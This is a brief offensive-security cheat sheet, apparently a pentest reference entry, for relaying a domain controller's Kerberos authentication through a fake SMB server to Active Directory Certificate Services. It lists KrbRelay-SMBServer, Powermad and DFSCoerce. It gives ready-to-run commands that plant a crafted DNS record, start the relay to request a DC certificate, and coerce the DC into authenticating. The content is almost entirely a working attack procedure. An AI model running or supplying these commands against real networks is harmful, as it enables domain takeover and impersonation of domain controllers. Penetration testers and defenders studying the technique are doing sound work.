Manual: https://github.com/decoder-it/KrbRelay-SMBServer

Tools: 
* https://github.com/decoder-it/KrbRelay-SMBServer
* https://github.com/Kevin-Robertson/Powermad
* https://github.com/decoder-it/DFSCoerce-exe-2

This krbrelay version acts as an SMB server (instead of DCOM) to relay Kerberos AP-REQ to CIFS or HTTP

```bash
#Create a DNS entry for the target server_name you want to relay the kerberos AP-REQ as: <server_name>1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA and #mapped to your listener/relay IP. Domain users can typically perform secure DNS updates, for example you can use powershell script invoke-dnsupdate

#on Windows attacker box:
invoke-DNSUpdate -DNSName adcs-mylab1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA -DNSData 192.168.1.88

# Relay the DC SMB authentication to HTTP (ADCS) web enrollment and request client certificate using a linux box redirecting to windows attacker machine on port 9999:
krbRelay.exe -spn http/adcs-mylab.mylab.local -redirecthost adcs-mylab1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA -endpoint certsrv  -adcs DomainController -listenerport 9999

#Trigger coerce from DC in another window:
DFSCoerce.exe -l adcs-mylab1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA  -t DC-2
```